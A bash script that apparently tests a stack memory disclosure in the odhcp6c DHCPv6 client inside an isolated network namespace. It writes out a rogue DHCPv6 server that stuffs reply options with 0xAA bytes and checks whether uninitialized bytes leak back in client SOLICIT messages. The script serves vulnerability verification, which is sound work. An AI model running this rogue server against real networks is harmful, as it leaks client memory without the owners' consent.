#!/bin/bash
# Demonstrate NON-ZERO stack disclosure: a server answers each SOLICIT with an
# ADVERTISE whose status-message + domain options are packed with 0xAA, so
# odhcp6c's reply parser dirties its stack with 0xAA. The empty STATE_IA_NA
# keeps it re-soliciting; we capture successive SOLICIT IA_NA bodies and look
# for 0xAA leaking through the 28 uninitialized bytes.
set -u
TSD="$(cd "$(dirname "${BASH_SOURCE[0]:-$0}")/../.." && pwd)"
VARIANT="${1:-master-fixes}"
NS=srv6
B=$TSD/build-dut
ODH="$B/dut-prefix/$VARIANT/sbin/odhcp6c"
LIB="$B/dut-prefix/$VARIANT/lib:$B/deps/lib"
sudo pkill -f sbin/odhcp6c 2>/dev/null; sudo pkill -f leaksrv 2>/dev/null
sudo ip netns del $NS 2>/dev/null; sudo ip link del odh-c 2>/dev/null; sleep 0.3
sudo ip netns add $NS
sudo ip link add odh-c type veth peer name odh-s
sudo ip link set odh-s netns $NS
sudo sysctl -q -w net.ipv6.conf.odh-c.accept_dad=0
sudo ip netns exec $NS sysctl -q -w net.ipv6.conf.odh-s.accept_dad=0
sudo ip link set odh-c up
sudo ip -6 addr add fe80::2/64 dev odh-c nodad
sudo ip netns exec $NS ip link set lo up
sudo ip netns exec $NS ip link set odh-s up
sudo ip netns exec $NS ip -6 addr add fe80::1/64 dev odh-s nodad
sleep 1
WD=$(mktemp -d); chmod 777 "$WD"
cat > "$WD/leaksrv.py" <<'PY'
import socket,struct
idx=socket.if_nametoindex("odh-s")
s=socket.socket(socket.AF_INET6,socket.SOCK_DGRAM)
s.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1)
s.bind(("::",547,0,idx))
mreq=socket.inet_pton(socket.AF_INET6,"ff02::1:2")+struct.pack("I",idx)
s.setsockopt(socket.IPPROTO_IPV6,socket.IPV6_JOIN_GROUP,mreq)
s.settimeout(10)
def o(c,d): return struct.pack("!HH",c,len(d))+d
SID=b"\x00\x03\x00\x01\x02\x00\x00\x00\x00\x01"
AA=b"\xaa"
seen=0
while True:
    try: d,f=s.recvfrom(4096)
    except socket.timeout: break
    if not d: continue
    mt=d[0]; xid=d[1:4]
    # extract clientid
    i=4; cid=b""
    while i+4<=len(d):
        c,l=struct.unpack("!HH",d[i:i+4]); v=d[i+4:i+4+l]
        if c==1: cid=v
        if c==3:  # dump the IA_NA body the client just sent
            body=v[12:]
            print("recv mt=%d SOLICIT IA_NA optlen=%d tail%d=%s"%(mt,l,len(body),body.hex()),flush=True)
        i+=4+l
    # Answer ADVERTISE (to SOLICIT) / REPLY, stuffed with 0xAA to dirty stack,
    # but DO NOT give a usable IA_NA address (empty IA_NA) so it keeps soliciting.
    rep=bytes([2 if mt==1 else 7])+xid
    rep+=o(1,cid)+o(2,SID)
    rep+=o(3,b"\x11\x22\x33\x44"+struct.pack("!II",1,2))        # empty IA_NA
    rep+=o(13,struct.pack("!H",2)+AA*300)                        # status msg: 0xAA x300
    rep+=o(24,AA*200)                                            # domain-list junk 0xAA
    rep+=o(23,AA*160)                                            # dns servers 0xAA
    try: s.sendto(rep,f)
    except OSError: pass
    seen+=1
    if seen>200: break
PY
sudo ip netns exec $NS python3 "$WD/leaksrv.py" > "$WD/srv.log" 2>&1 &
sleep 0.5
sudo sh -c "LD_LIBRARY_PATH=$LIB timeout 10 $ODH -e -l3 -N try -P 56 odh-c > $WD/odh.out 2>$WD/odh.err &"
sleep 11
echo "=== VARIANT=$VARIANT : SOLICIT IA_NA tails seen by server ==="
grep -aE "IA_NA optlen" "$WD/srv.log" | sort -u | head -20
echo "=== any 0xAA leak? ==="
grep -aE "IA_NA optlen" "$WD/srv.log" | grep -ai "aa" | grep -aviE "optlen=12 tail0=$" | head
sudo pkill -f sbin/odhcp6c 2>/dev/null; sudo pkill -f leaksrv 2>/dev/null; sudo ip netns del $NS 2>/dev/null; sudo ip link del odh-c 2>/dev/null
echo "WD=$WD"
